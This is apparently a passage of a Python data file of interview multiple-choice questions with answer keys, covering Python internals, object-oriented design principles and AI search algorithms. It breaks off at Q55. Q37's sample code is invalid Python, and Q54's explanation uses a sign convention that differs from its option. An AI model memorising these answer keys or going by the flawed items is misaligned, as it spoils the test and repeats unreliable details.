"""
mcq_questions_part2.py
Questions 31 to 90 covering Python, OOPS, AI, Machine Learning, Cloud Computing, and Cyber Security.
"""

MCQ_PART2 = [
    # =========================================================================
    # TOPIC 4: PYTHON (Q31 - Q40)
    # =========================================================================
    {
        "id": 31,
        "topic": "Python",
        "subtopic": "Global Interpreter Lock (GIL)",
        "difficulty": "Intermediate",
        "scenario": "A data scientist writes a Python script with 8 `threading.Thread` workers to compute matrix multiplications across an 8-core CPU. To their surprise, running the script with 8 threads takes longer than running with a single thread.",
        "question": "What core mechanism in CPython causes multi-threaded CPU-bound programs to perform slower than single-threaded equivalents?",
        "options": [
            {"id": "A", "text": "Python does not support true OS kernel threads."},
            {"id": "B", "text": "The Global Interpreter Lock (GIL) enforces that only one thread executes Python bytecode at any given moment, adding mutex acquisition and context switching overhead across cores."},
            {"id": "C", "text": "CPython threads are simulated using user-space greenlets."},
            {"id": "D", "text": "The Python memory allocator does not allow shared memory across threads."}
        ],
        "correctOption": "B",
        "explanation": "CPython uses a Global Interpreter Lock (GIL) to prevent race conditions in its reference-counting memory management. As a result, CPU-bound threads cannot execute simultaneously in parallel across multiple CPU cores. Context switching and lock contention make it slower than a single thread. CPU-bound work requires `multiprocessing` or native C-extensions (NumPy/Cython).",
        "keyTakeaway": "In CPython, multithreading scales I/O-bound tasks; CPU-bound tasks must use multiprocessing or bypass the GIL.",
        "companies": ["Google", "Amazon", "Meta", "Payoda"],
        "tags": ["python", "gil", "multithreading", "concurrency"]
    },
    {
        "id": 32,
        "topic": "Python",
        "subtopic": "Default Mutable Arguments",
        "difficulty": "Beginner",
        "scenario": "Consider the following Python function definition and calls:\n```python\ndef add_item(item, target_list=[]):\n    target_list.append(item)\n    return target_list\n\nprint(add_item('A'))\nprint(add_item('B'))\n```",
        "question": "What is printed when these two lines execute, and why?",
        "options": [
            {"id": "A", "text": "['A'] then ['B'] because default arguments are re-created on each call."},
            {"id": "B", "text": "['A'] then ['A', 'B'] because default arguments are evaluated once at function definition time, sharing the same list object across invocations."},
            {"id": "C", "text": "['A'] then ['A'] because list appending is immutable."},
            {"id": "D", "text": "A TypeError exception is thrown."}
        ],
        "correctOption": "B",
        "explanation": "In Python, default arguments are evaluated only once when the `def` statement executes at module load time, not on each call. If the default is a mutable object (like a list or dict), mutations persist across subsequent function invocations. The idiom is to use `target_list=None` and initialize inside the function (`if target_list is None: target_list = []`).",
        "keyTakeaway": "Never use mutable objects as default arguments in Python; use None sentinel and initialize inside the function.",
        "companies": ["Microsoft", "TCS", "Accenture", "Cognizant"],
        "tags": ["python", "mutable-default", "gotchas", "function-arguments"]
    },
    {
        "id": 33,
        "topic": "Python",
        "subtopic": "Generators vs List Comprehension Memory",
        "difficulty": "Intermediate",
        "scenario": "A log analysis script needs to process a 15GB access log file on a server with only 4GB of RAM. The engineer wants to read lines, strip whitespace, and filter for 500 status codes.",
        "question": "Which Python construct processes the file in O(1) auxiliary memory without loading all lines into RAM at once?",
        "options": [
            {"id": "A", "text": "List comprehension: `[line.strip() for line in open('access.log') if '500' in line]`"},
            {"id": "B", "text": "Generator expression: `(line.strip() for line in open('access.log') if '500' in line)`"},
            {"id": "C", "text": "Reading the entire file with `f.readlines()` followed by a `for` loop."},
            {"id": "D", "text": "Pandas DataFrame: `pd.read_csv('access.log')`."}
        ],
        "correctOption": "B",
        "explanation": "List comprehensions eagerly evaluate and materialize all elements in memory as a single full Python list, immediately throwing MemoryError on a 15GB file. Generator expressions use parentheses and are evaluated lazily via the iterator protocol (`yield`), streaming one line at a time into memory as needed.",
        "keyTakeaway": "Use generator expressions and iterators to stream large datasets without blowing up heap memory.",
        "companies": ["Amazon", "Google", "Zoho", "Freshworks"],
        "tags": ["python", "generators", "memory-optimization", "iterators"]
    },
    {
        "id": 34,
        "topic": "Python",
        "subtopic": "Decorators & Metadata Preservation",
        "difficulty": "Intermediate",
        "scenario": "A developer writes an authentication decorator:\n```python\ndef require_auth(func):\n    def wrapper(*args, **kwargs):\n        # check token\n        return func(*args, **kwargs)\n    return wrapper\n\n@require_auth\ndef get_user_profile():\n    '''Returns user profile data.'''\n    pass\n```\nWhen running automated documentation generators and Flask endpoint inspection, `get_user_profile.__name__` returns `'wrapper'` instead of `'get_user_profile'`.",
        "question": "Which standard library decorator should be applied to `wrapper` to preserve the original function's name and docstring?",
        "options": [
            {"id": "A", "text": "`@functools.wraps(func)`"},
            {"id": "B", "text": "`@property`"},
            {"id": "C", "text": "`@contextlib.contextmanager`"},
            {"id": "D", "text": "`@staticmethod`"}
        ],
        "correctOption": "A",
        "explanation": "`functools.wraps` copies over function metadata (name, docstring, annotations, module) from the wrapped function to the wrapper closure. Without it, reflection and debugging tools see the inner wrapper name, which breaks API routers like Flask or FastAPI.",
        "keyTakeaway": "Always decorate your wrapper functions with @functools.wraps(func) to preserve function introspection metadata.",
        "companies": ["Amazon", "Uber", "Deloitte", "IBM"],
        "tags": ["python", "decorators", "functools", "metaprogramming"]
    },
    {
        "id": 35,
        "topic": "Python",
        "subtopic": "Shallow Copy vs Deep Copy",
        "difficulty": "Beginner",
        "scenario": "Consider the following Python snippet:\n```python\nimport copy\noriginal = {'id': 1, 'tags': ['admin', 'dev']}\nshallow = copy.copy(original)\ndeep = copy.deepcopy(original)\nshallow['tags'].append('sales')\ndeep['tags'].append('hr')\nprint(original['tags'])\n```",
        "question": "What does `print(original['tags'])` output?",
        "options": [
            {"id": "A", "text": "['admin', 'dev', 'sales']"},
            {"id": "B", "text": "['admin', 'dev', 'sales', 'hr']"},
            {"id": "C", "text": "['admin', 'dev']"},
            {"id": "D", "text": "['admin', 'dev', 'hr']"}
        ],
        "correctOption": "A",
        "explanation": "`copy.copy` creates a shallow copy: it creates a new outer dictionary, but nested compound objects (the list in `'tags'`) are copied by reference. Modifying `shallow['tags']` modifies `original['tags']`. `copy.deepcopy` recursively clones all nested objects, so modifying `deep['tags']` leaves `original` unaffected.",
        "keyTakeaway": "Shallow copy shares references to nested mutable objects; deep copy creates entirely independent cloned copies.",
        "companies": ["Infosys", "TCS", "Accenture", "Wipro"],
        "tags": ["python", "shallow-copy", "deep-copy", "pointers"]
    },
    {
        "id": 36,
        "topic": "Python",
        "subtopic": "Asyncio & Event Loop Blocking",
        "difficulty": "Advanced",
        "scenario": "An asynchronous microservice built using FastAPI and `asyncio` has an endpoint defined as:\n```python\n@app.get('/metrics')\nasync def compute_metrics():\n    time.sleep(5) # simulates slow computation\n    return {'status': 'done'}\n```\nWhile one client hits `/metrics`, all other incoming HTTP requests to other fast endpoints time out.",
        "question": "Why does calling `time.sleep(5)` freeze the entire web server, and what is the proper asynchronous fix?",
        "options": [
            {"id": "A", "text": "`time.sleep()` is a synchronous blocking syscall that halts Python's single-threaded asyncio event loop; replace with `await asyncio.sleep(5)` or offload to thread pool via `run_in_executor`."},
            {"id": "B", "text": "FastAPI does not support asynchronous endpoints."},
            {"id": "C", "text": "The Python socket buffer overflowed."},
            {"id": "D", "text": "The operating system killed the worker process."}
        ],
        "correctOption": "A",
        "explanation": "`asyncio` runs on a single thread using cooperative multitasking. An asynchronous function must yield execution back to the event loop using `await`. Calling synchronous blocking operations (like `time.sleep()`, standard `requests.get()`, or blocking database queries) blocks the entire thread, halting all concurrent tasks.",
        "keyTakeaway": "Never call blocking synchronous code directly inside async coroutines; use async/await or asyncio.to_thread().",
        "companies": ["FastAPI (Tiangolo)", "Google", "Amazon", "Payoda"],
        "tags": ["python", "asyncio", "event-loop", "fastapi"]
    },
    {
        "id": 37,
        "topic": "Python",
        "subtopic": "Method Resolution Order (MRO)",
        "difficulty": "Advanced",
        "scenario": "Consider the following multiple inheritance hierarchy in Python:\n```python\nclass A: def ping(self): print('A')\nclass B(A): def ping(self): print('B')\nclass C(A): def ping(self): print('C')\nclass D(B, C): pass\nd = D()\nd.ping()\n```",
        "question": "What is printed, and what algorithm dictates Python's Method Resolution Order (MRO)?",
        "options": [
            {"id": "A", "text": "B, using C3 Linearization Algorithm"},
            {"id": "B", "text": "A, using Depth-First Search with right-first traversal"},
            {"id": "C", "text": "C, using Breadth-First Search"},
            {"id": "D", "text": "Throws a MultipleInheritanceAmbiguityError at runtime"}
        ],
        "correctOption": "A",
        "explanation": "Python 2.3+ uses the C3 Linearization algorithm to compute a monotonic Method Resolution Order (`D.mro()`). For `class D(B, C)`, the search order is D -> B -> C -> A -> object. Because `B` overrides `ping()` and appears before `C` in `D(B, C)`, `B.ping()` is called.",
        "keyTakeaway": "Python resolves multiple inheritance orders using C3 Linearization (inspectable via Class.mro()).",
        "companies": ["Google", "Meta", "Amazon", "Cognizant"],
        "tags": ["python", "mro", "c3-linearization", "inheritance"]
    },
    {
        "id": 38,
        "topic": "Python",
        "subtopic": "Object Creation (__new__ vs __init__)",
        "difficulty": "Intermediate",
        "scenario": "A software engineer needs to implement an immutable class subclassing Python's built-in `tuple` or create a Singleton class where every instantiation returns the exact same object reference.",
        "question": "Which dunder method must be overridden to control the actual creation and return value of the new object instance before initialization?",
        "options": [
            {"id": "A", "text": "`__init__(self, *args)`"},
            {"id": "B", "text": "`__new__(cls, *args)`"},
            {"id": "C", "text": "`__call__(self)`"},
            {"id": "D", "text": "`__enter__(self)`"}
        ],
        "correctOption": "B",
        "explanation": "`__new__` is the static method responsible for creating and returning the object instance in memory. `__init__` only initializes an already created instance (`self`) and cannot return anything. To subclass immutables (like `tuple`, `str`, `int`) or implement Singletons, you must override `__new__`.",
        "keyTakeaway": "__new__ creates and returns the object instance; __init__ merely initializes an existing instance.",
        "companies": ["Amazon", "Microsoft", "Zoho", "Capgemini"],
        "tags": ["python", "new-vs-init", "singleton", "metaclass"]
    },
    {
        "id": 39,
        "topic": "Python",
        "subtopic": "Module Imports & Circular Dependencies",
        "difficulty": "Intermediate",
        "scenario": "Two Python files in a web project import each other at top-level:\nIn `user.py`: `from auth import verify_token`\nIn `auth.py`: `from user import get_user_by_id`\nRunning the app results in: `ImportError: cannot import name 'verify_token' from partially initialized module 'auth'`.",
        "question": "Why did this circular import error occur, and what is the standard architectural fix?",
        "options": [
            {"id": "A", "text": "Python modules are executed top-to-bottom upon import. When user.py runs, it pauses to load auth.py, which immediately attempts to read verify_token before auth.py has defined it. Resolve by moving the import inside the specific function (lazy import) or refactoring shared models into a separate module."},
            {"id": "B", "text": "Python forbids splitting code across multiple files in the same directory."},
            {"id": "C", "text": "The Python interpreter ran out of disk inodes."},
            {"id": "D", "text": "Modules must always be compiled with Cython first."}
        ],
        "correctOption": "A",
        "explanation": "Circular dependencies fail because Python tracks modules in `sys.modules`. While `user.py` is halfway through executing, it imports `auth.py`, which immediately needs attributes from `user.py` that have not yet been evaluated. Refactoring shared dependencies into a third module (e.g. `models.py`) or deferring the import inside the calling function solves this.",
        "keyTakeaway": "Circular imports occur when modules cross-import before execution finishes. Refactor shared dependencies into a separate module.",
        "companies": ["Amazon", "Google", "TCS", "Accenture"],
        "tags": ["python", "circular-import", "module-system", "architecture"]
    },
    {
        "id": 40,
        "topic": "Python",
        "subtopic": "Garbage Collection & Reference Cycles",
        "difficulty": "Advanced",
        "scenario": "In a long-running Python batch worker, Object A holds a reference to Object B, and Object B holds a reference to Object A (`a.b = b; b.a = a`). The code executes `del a; del b`.",
        "question": "How does CPython reclaim the memory occupied by these two objects despite their reference count never dropping to zero?",
        "options": [
            {"id": "A", "text": "It can never be reclaimed, causing a permanent memory leak."},
            {"id": "B", "text": "CPython's generational cyclic garbage collector periodically detects unreachable isolated reference cycles using pointer-graph traversal and frees them."},
            {"id": "C", "text": "The operating system automatically reclaims references when functions return."},
            {"id": "D", "text": "The Global Interpreter Lock resets reference counts every 1,000 instructions."}
        ],
        "correctOption": "B",
        "explanation": "CPython's primary memory management is Reference Counting. Reference cycles (A -> B -> A) keep reference counts at >= 1. To resolve this, CPython includes a secondary cyclic garbage collector (`gc` module) with 3 generations (Gen 0, 1, 2) that detects unreachable reference clusters and breaks them.",
        "keyTakeaway": "Python uses reference counting for immediate cleanup and a generational cyclic garbage collector to reclaim circular references.",
        "companies": ["Google", "Meta", "Amazon", "Deloitte"],
        "tags": ["python", "garbage-collection", "reference-counting", "cyclic-gc"]
    },

    # =========================================================================
    # TOPIC 5: OOPS (Q41 - Q50)
    # =========================================================================
    {
        "id": 41,
        "topic": "OOPS",
        "subtopic": "SOLID Principles (Open/Closed Principle)",
        "difficulty": "Intermediate",
        "scenario": "A payments microservice handles payments via a class with an `if-else` ladder:\n```java\npublic void processPayment(String method, double amount) {\n    if (method.equals(\"CREDIT_CARD\")) { ... }\n    else if (method.equals(\"PAYPAL\")) { ... }\n    else if (method.equals(\"CRYPTO\")) { ... }\n}\n```\nEvery time a new payment provider (e.g., Apple Pay) is introduced, developers must edit this existing class, risking regressions.",
        "question": "Which SOLID design principle is violated, and what design pattern resolves this cleanly?",
        "options": [
            {"id": "A", "text": "Open/Closed Principle (software entities should be open for extension, but closed for modification); resolve using the Strategy Pattern with a PaymentStrategy interface."},
            {"id": "B", "text": "Single Responsibility Principle; resolve by converting all methods to private static."},
            {"id": "C", "text": "Interface Segregation Principle; resolve by deleting the payment class."},
            {"id": "D", "text": "Law of Demeter; resolve by passing global database sessions."}
        ],
        "correctOption": "A",
        "explanation": "The Open/Closed Principle states that code should be extendable without modifying existing verified code. The Strategy Pattern defines a common `PaymentStrategy` interface. New payment methods are added simply by creating new classes implementing the interface, leaving existing classes untouched.",
        "keyTakeaway": "Adhere to the Open/Closed Principle by using polymorphism and Strategy Pattern instead of branching if-else ladders.",
        "companies": ["Amazon", "Microsoft", "Zoho", "Accenture"],
        "tags": ["solid", "open-closed-principle", "strategy-pattern", "oops"]
    },
    {
        "id": 42,
        "topic": "OOPS",
        "subtopic": "Multiple Inheritance & Default Methods",
        "difficulty": "Intermediate",
        "scenario": "In Java 8+, Interface `A` and Interface `B` both define a `default void display() { ... }` method with different implementations. A class `C` implements both `A` and `B` without overriding `display()`.",
        "question": "What happens when the code is compiled?",
        "options": [
            {"id": "A", "text": "Class C automatically inherits the implementation from Interface A because it was declared first: `implements A, B`."},
            {"id": "B", "text": "Compilation error occurs due to duplicate default methods; Class C must explicitly override `display()` and resolve ambiguity (e.g., `A.super.display()`)."},
            {"id": "C", "text": "The JVM chooses the method with the smaller bytecode size."},
            {"id": "D", "text": "Interface B's method silently overrides Interface A's method."}
        ],
        "correctOption": "B",
        "explanation": "To prevent the classic 'Diamond Problem' of multiple inheritance, Java requires the implementing class to explicitly override the conflicting default method and specify which interface implementation to invoke (e.g. `A.super.display()`) or provide a new implementation. Leaving it unresolved causes a compiler error.",
        "keyTakeaway": "Conflicting interface default methods must be explicitly resolved in the implementing class to eliminate diamond ambiguity.",
        "companies": ["Oracle", "Amazon", "Infosys", "Cognizant"],
        "tags": ["oops", "diamond-problem", "default-methods", "java"]
    },
    {
        "id": 43,
        "topic": "OOPS",
        "subtopic": "Polymorphism & Dynamic Dispatch",
        "difficulty": "Beginner",
        "scenario": "Consider the following Java code:\n```java\nclass Animal { void sound() { System.out.print(\"Animal \"); } }\nclass Dog extends Animal { void sound() { System.out.print(\"Bark \"); } }\n\nAnimal a = new Dog();\na.sound();\n```",
        "question": "Which method is invoked at runtime and why?",
        "options": [
            {"id": "A", "text": "Animal.sound() because the reference type is Animal (Static Binding)."},
            {"id": "B", "text": "Dog.sound() because the actual object instance in memory is Dog (Dynamic Method Dispatch via vtable)."},
            {"id": "C", "text": "Both methods execute sequentially."},
            {"id": "D", "text": "A runtime ClassCastException is thrown."}
        ],
        "correctOption": "B",
        "explanation": "Java resolves instance method calls at runtime using Dynamic Method Dispatch based on the actual object type in the heap (`new Dog()`), not the compile-time reference type (`Animal a`). The JVM looks up the method in the object's virtual method table (`vtable`).",
        "keyTakeaway": "Runtime polymorphism (overriding) invokes methods based on the underlying object type in memory via dynamic dispatch.",
        "companies": ["TCS", "Accenture", "Wipro", "Infosys"],
        "tags": ["polymorphism", "dynamic-dispatch", "vtable", "overriding"]
    },
    {
        "id": 44,
        "topic": "OOPS",
        "subtopic": "Composition vs Inheritance",
        "difficulty": "Intermediate",
        "scenario": "In a logistics application, an engineer wants to build an `InstrumentedHashSet` that counts total elements added. They inherit from Java's `HashSet<E>` and override `add()` to increment count, and `addAll()` to increment count by collection size and call `super.addAll()`. When inserting 3 items via `addAll()`, the count incorrectly records 6.",
        "question": "Why did inheritance fail (the Brittle Base Class Problem), and how does Composition solve it?",
        "options": [
            {"id": "A", "text": "`HashSet.addAll()` internally calls `add()`, causing double counting. Composition solves this by wrapping an internal `Set` instance and delegating calls, avoiding hidden base-class implementation dependencies."},
            {"id": "B", "text": "Java collections cannot be subclassed."},
            {"id": "C", "text": "The JVM multi-threaded the addition."},
            {"id": "D", "text": "The count variable overflowed."}
        ],
        "correctOption": "A",
        "explanation": "Inheritance exposes subclasses to the internal implementation details of parent classes. `HashSet.addAll()` internally iterates and calls its own `add()` method, causing the subclass override to increment the count twice. Favoring Composition (wrapping a private `Set` and delegating) prevents coupling to internal parent method chains.",
        "keyTakeaway": "Prefer composition over inheritance to prevent brittle base class bugs caused by unexpected parent class self-calls.",
        "companies": ["Google", "Amazon", "Microsoft", "Zoho"],
        "tags": ["composition-over-inheritance", "brittle-base-class", "design-principles", "oops"]
    },
    {
        "id": 45,
        "topic": "OOPS",
        "subtopic": "Singleton Pattern & Double-Checked Locking",
        "difficulty": "Advanced",
        "scenario": "A developer writes a thread-safe Singleton:\n```java\npublic class DatabaseConnection {\n    private static volatile DatabaseConnection instance;\n    private DatabaseConnection() {}\n    public static DatabaseConnection getInstance() {\n        if (instance == null) {\n            synchronized (DatabaseConnection.class) {\n                if (instance == null) {\n                    instance = new DatabaseConnection();\n                }\n            }\n        }\n        return instance;\n    }\n}\n```",
        "question": "Why is the `volatile` modifier strictly mandatory on the `instance` variable in this Double-Checked Locking pattern?",
        "options": [
            {"id": "A", "text": "To prevent CPU instruction reordering during `new DatabaseConnection()` (allocating memory -> writing reference to instance -> executing constructor), which could allow another thread to see a partially constructed non-null object."},
            {"id": "B", "text": "To serialize database queries across the network."},
            {"id": "C", "text": "Because synchronized blocks cannot read non-volatile variables."},
            {"id": "D", "text": "To allow the object to be garbage collected when not in use."}
        ],
        "correctOption": "A",
        "explanation": "Without `volatile`, the JVM and CPU can reorder the instructions for `instance = new DatabaseConnection()` such that the memory pointer is assigned to `instance` BEFORE the constructor finishes executing. A concurrent thread executing the first `if (instance == null)` check sees a non-null reference and attempts to use an uninitialized object.",
        "keyTakeaway": "Double-Checked Locking requires volatile to establish a happens-before relationship and prevent instruction reordering bugs.",
        "companies": ["Amazon", "Google", "Microsoft", "Goldman Sachs"],
        "tags": ["singleton", "double-checked-locking", "instruction-reordering", "concurrency"]
    },
    {
        "id": 46,
        "topic": "OOPS",
        "subtopic": "Factory Method vs Abstract Factory",
        "difficulty": "Intermediate",
        "scenario": "A cross-platform desktop UI library needs to support Mac and Windows themes. On Mac, it must generate a MacButton and MacCheckbox. On Windows, it must generate a WindowsButton and WindowsCheckbox. The system must guarantee that a MacButton is never mixed with a WindowsCheckbox in the same UI view.",
        "question": "Which creational design pattern is designed specifically to produce families of related or dependent objects without specifying their concrete classes?",
        "options": [
            {"id": "A", "text": "Abstract Factory Pattern"},
            {"id": "B", "text": "Prototype Pattern"},
            {"id": "C", "text": "Decorator Pattern"},
            {"id": "D", "text": "Adapter Pattern"}
        ],
        "correctOption": "A",
        "explanation": "Abstract Factory defines an interface for creating families of related products (`createButton()`, `createCheckbox()`). Concrete factories (`MacFactory`, `WindowsFactory`) ensure that the resulting widgets are consistent with each other, enforcing family compatibility across the application.",
        "keyTakeaway": "Use Abstract Factory to instantiate families of related products, guaranteeing consistent component sets across environments.",
        "companies": ["Microsoft", "Apple", "Payoda", "TCS"],
        "tags": ["abstract-factory", "design-patterns", "oops", "creational"]
    },
    {
        "id": 47,
        "topic": "OOPS",
        "subtopic": "Liskov Substitution Principle (LSP)",
        "difficulty": "Intermediate",
        "scenario": "In a geometry drawing application, a developer creates a `Rectangle` class with `setWidth()` and `setHeight()`. Later, they create a `Square` subclass where setting width automatically sets height to match. A test function `verifyArea(Rectangle r)` sets width to 5 and height to 4, expecting an area of 20, but fails with area 16 when passed an instance of `Square`.",
        "question": "Which SOLID principle did this inheritance hierarchy violate?",
        "options": [
            {"id": "A", "text": "Liskov Substitution Principle (LSP): Subtypes must be substitutable for their base types without altering the correctness of the program."},
            {"id": "B", "text": "Interface Segregation Principle"},
            {"id": "C", "text": "Single Responsibility Principle"},
            {"id": "D", "text": "Dependency Inversion Principle"}
        ],
        "correctOption": "A",
        "explanation": "Liskov Substitution Principle dictates that if S is a subtype of T, objects of type T should be replaceable with objects of type S without breaking invariants. Because `Square` changes the post-condition behavior of `Rectangle` (mutating height when width is changed), it violates LSP despite mathematical intuition.",
        "keyTakeaway": "Subclasses must preserve base class behavioral contracts; if a subclass breaks parent invariants, it violates LSP.",
        "companies": ["Amazon", "Google", "Accenture", "Cognizant"],
        "tags": ["lsp", "solid", "inheritance", "oops"]
    },
    {
        "id": 48,
        "topic": "OOPS",
        "subtopic": "Observer Pattern & Memory Leaks",
        "difficulty": "Intermediate",
        "scenario": "A stock trading desktop client registers hundreds of price display panels as listeners on a singleton `MarketDataSubject`. When users close a panel tab, the UI is dismissed, but profiling shows RAM continuously climbing until an OOM occurs.",
        "question": "What common object-oriented anti-pattern (Lapsed Listener Problem) caused this memory leak, and what is the fix?",
        "options": [
            {"id": "A", "text": "The long-lived `MarketDataSubject` retains strong references to closed panel instances in its listener list, preventing GC; fix by unregistering on close or using `WeakReference` for listeners."},
            {"id": "B", "text": "Java UI components are never garbage collected by design."},
            {"id": "C", "text": "The CPU cache held references to the destroyed panels."},
            {"id": "D", "text": "The Singleton pattern corrupts the JVM heap."}
        ],
        "correctOption": "A",
        "explanation": "The Lapsed Listener Problem occurs in the Observer pattern when an observer registers with a subject with a longer lifecycle. The subject's strong reference keeps the observer reachable in the GC root graph, preventing memory reclamation. Observers must unregister when destroyed, or subjects should store `WeakReference<Observer>`.",
        "keyTakeaway": "Always deregister event listeners or use weak references to prevent long-lived publishers from leaking subscriber memory.",
        "companies": ["Bloomberg", "Goldman Sachs", "Microsoft", "Zoho"],
        "tags": ["observer-pattern", "memory-leak", "weak-references", "oops"]
    },
    {
        "id": 49,
        "topic": "OOPS",
        "subtopic": "Dependency Inversion Principle (DIP)",
        "difficulty": "Beginner",
        "scenario": "A class `OrderService` directly instantiates its database dependency using `private MySQLDatabase db = new MySQLDatabase();` in its constructor. When switching to PostgreSQL, the entire `OrderService` class must be modified and recompiled.",
        "question": "How should this class be refactored to satisfy the Dependency Inversion Principle (DIP)?",
        "options": [
            {"id": "A", "text": "Have `OrderService` depend on an abstraction (`DatabaseInterface`), injecting the concrete implementation via constructor injection."},
            {"id": "B", "text": "Inherit `OrderService` from `MySQLDatabase`."},
            {"id": "C", "text": "Make all database methods public static in `MySQLDatabase`."},
            {"id": "D", "text": "Write a bash script to replace class names at runtime."}
        ],
        "correctOption": "A",
        "explanation": "The Dependency Inversion Principle states: High-level modules should not depend on low-level modules; both should depend on abstractions. Injecting a `DatabaseInterface` into `OrderService` allows swapping MySQL for PostgreSQL or mock databases for unit testing without altering `OrderService`.",
        "keyTakeaway": "Depend on abstractions rather than concrete classes; use constructor dependency injection to decouple components.",
        "companies": ["Amazon", "Microsoft", "Capgemini", "Infosys"],
        "tags": ["dip", "solid", "dependency-injection", "loose-coupling"]
    },
    {
        "id": 50,
        "topic": "OOPS",
        "subtopic": "Structural Patterns (Adapter vs Decorator vs Facade)",
        "difficulty": "Intermediate",
        "scenario": "An e-commerce system has complex internal subsystems for Inventory, Tax Calculation, Shipping, and Billing. The frontend mobile app team requests a simple, single method `checkout(orderId)` that coordinates all these subsystems behind the scenes.",
        "question": "Which structural design pattern provides a simplified, unified high-level interface to a complex subsystem?",
        "options": [
            {"id": "A", "text": "Facade Pattern"},
            {"id": "B", "text": "Adapter Pattern"},
            {"id": "C", "text": "Bridge Pattern"},
            {"id": "D", "text": "Flyweight Pattern"}
        ],
        "correctOption": "A",
        "explanation": "The Facade Pattern provides a simple unified interface over a set of complex subsystems (Inventory, Tax, Shipping). An Adapter converts an existing incompatible interface into a target interface. A Decorator adds dynamic responsibilities without modifying original classes.",
        "keyTakeaway": "Facade provides a simplified high-level gateway to complex subsystem operations.",
        "companies": ["Amazon", "Google", "Freshworks", "TCS"],
        "tags": ["facade-pattern", "adapter", "decorator", "structural-patterns"]
    },

    # =========================================================================
    # TOPIC 6: ARTIFICIAL INTELLIGENCE (Q51 - Q60)
    # =========================================================================
    {
        "id": 51,
        "topic": "Artificial Intelligence",
        "subtopic": "A* Search & Heuristic Admissibility",
        "difficulty": "Intermediate",
        "scenario": "An autonomous delivery robot navigates a grid map using the A* Search algorithm with heuristic `h(n)`. In field testing, the robot frequently chooses a longer sub-optimal route over the true shortest path.",
        "question": "What property must the heuristic function `h(n)` satisfy to guarantee that A* Search always returns the optimal (shortest) path on a graph?",
        "options": [
            {"id": "A", "text": "Admissibility (never overestimating the true cost to reach the goal) and Consistency/Monotonicity."},
            {"id": "B", "text": "The heuristic must always equal zero (Breadth-First Search)."},
            {"id": "C", "text": "The heuristic must overestimate costs by at least 15% to prune branches."},
            {"id": "D", "text": "The heuristic must be non-linear and non-differentiable."}
        ],
        "correctOption": "A",
        "explanation": "A* is mathematically guaranteed to find the optimal shortest path if its heuristic `h(n)` is admissible (i.e. `h(n) <= h*(n)` where `h*` is the true minimal cost). If `h(n)` overestimates, A* may discard an optimal path because it prematurely appeared too costly.",
        "keyTakeaway": "An admissible heuristic never overestimates the actual distance to the goal, ensuring A* optimality.",
        "companies": ["Google", "Tesla", "Amazon Robotics", "Waymo"],
        "tags": ["a-star", "heuristic-search", "admissibility", "pathfinding"]
    },
    {
        "id": 52,
        "topic": "Artificial Intelligence",
        "subtopic": "Adversarial Search (Alpha-Beta Pruning)",
        "difficulty": "Advanced",
        "scenario": "A chess engine searches game trees using the Minimax algorithm with Alpha-Beta pruning to depth 6. With random move ordering, the engine searches 1,000,000 game states before selecting a move.",
        "question": "What is the theoretical search complexity reduction of Alpha-Beta pruning if moves are ordered perfectly (best moves evaluated first)?",
        "options": [
            {"id": "A", "text": "From O(b^d) down to O(b^(d/2)), effectively doubling the search depth in the same compute time."},
            {"id": "B", "text": "From O(b^d) down to O(log d)."},
            {"id": "C", "text": "Pruning has zero effect on search tree size."},
            {"id": "D", "text": "It eliminates all minimax evaluations entirely."}
        ],
        "correctOption": "A",
        "explanation": "With optimal move ordering (evaluating killer/best moves first), Alpha-Beta pruning prunes maximum branches, reducing effective branching factor from `b` to `sqrt(b)`. Its time complexity drops from O(b^d) to O(b^(d/2)), enabling game engines to search twice as deep in the same amount of time.",
        "keyTakeaway": "Alpha-Beta pruning with optimal move ordering halves effective search depth exponent to O(b^(d/2)).",
        "companies": ["DeepMind", "IBM", "Microsoft", "Payoda"],
        "tags": ["minimax", "alpha-beta-pruning", "game-theory", "adversarial-search"]
    },
    {
        "id": 53,
        "topic": "Artificial Intelligence",
        "subtopic": "Constraint Satisfaction Problems (CSP)",
        "difficulty": "Intermediate",
        "scenario": "An AI solver generates college timetable scheduling using Constraint Satisfaction Problems (CSP). Standard backtracking search suffers from excessive thrashing, exploring deep dead-end branches before detecting that a classroom has no available slots left.",
        "question": "Which inference technique detects future domain wipeouts immediately after assigning a variable by checking connected unassigned neighbors?",
        "options": [
            {"id": "A", "text": "Forward Checking / Arc Consistency (AC-3)"},
            {"id": "B", "text": "Simulated Annealing"},
            {"id": "C", "text": "Genetic Crossover"},
            {"id": "D", "text": "Depth-First Iterative Deepening"}
        ],
        "correctOption": "A",
        "explanation": "Forward Checking inspects remaining valid values in the domains of unassigned variables connected by constraints whenever a variable is assigned. If any domain becomes empty (wipeout), it backtracks immediately. Arc Consistency (AC-3) extends this across multi-hop constraint networks.",
        "keyTakeaway": "Forward Checking and AC-3 prune CSP search trees by filtering inconsistent domain values before descending dead-ends.",
        "companies": ["Amazon", "Google", "Infosys", "Deloitte"],
        "tags": ["csp", "forward-checking", "arc-consistency", "backtracking"]
    },
    {
        "id": 54,
        "topic": "Artificial Intelligence",
        "subtopic": "Local Search & Simulated Annealing",
        "difficulty": "Intermediate",
        "scenario": "A circuit design optimization algorithm attempts to minimize wiring length using standard Hill Climbing search. The algorithm consistently gets trapped in suboptimal local minima early in the process and terminates prematurely.",
        "question": "How does Simulated Annealing escape local minima traps during early stages of optimization?",
        "options": [
            {"id": "A", "text": "It accepts inferior moves with probability e^(-deltaE / T), where high initial temperature T permits exploration and gradually cools down to exploitation."},
            {"id": "B", "text": "It restarts from the goal state backwards."},
            {"id": "C", "text": "It converts the discrete graph into continuous neural weights."},
            {"id": "D", "text": "It doubles the hill climb gradient velocity."}
        ],
        "correctOption": "A",
        "explanation": "Simulated Annealing mimics metallurgical annealing. When a candidate move is worse (`deltaE < 0`), it is still accepted with probability `P = e^(deltaE / T)`. At high temperatures (early phase), the algorithm accepts bad moves frequently to bounce out of local minima; as `T` approaches 0, it acts as standard greedy gradient descent.",
        "keyTakeaway": "Simulated Annealing accepts downhill moves probabilistically based on temperature to escape local optima.",
        "companies": ["Intel", "NVIDIA", "Amazon", "IBM"],
        "tags": ["simulated-annealing", "local-search", "optimization", "hill-climbing"]
    },
    {
        "id": 55,
        "topic": "Artificial Intelligence",
        "subtopic": "Uninformed vs Informed Search",
        "difficulty": "Beginner",
        "scenario": "A navigation GPS system must calculate the shortest driving route between two cities on a road network where road segments have different distance costs (weights).",
        "question": "Which uninformed search algorithm is guaranteed to find the lowest-cost path on graphs with non-negative edge costs?",
        "options": [
            {"id": "A", "text": "Breadth-First Search (BFS)"},
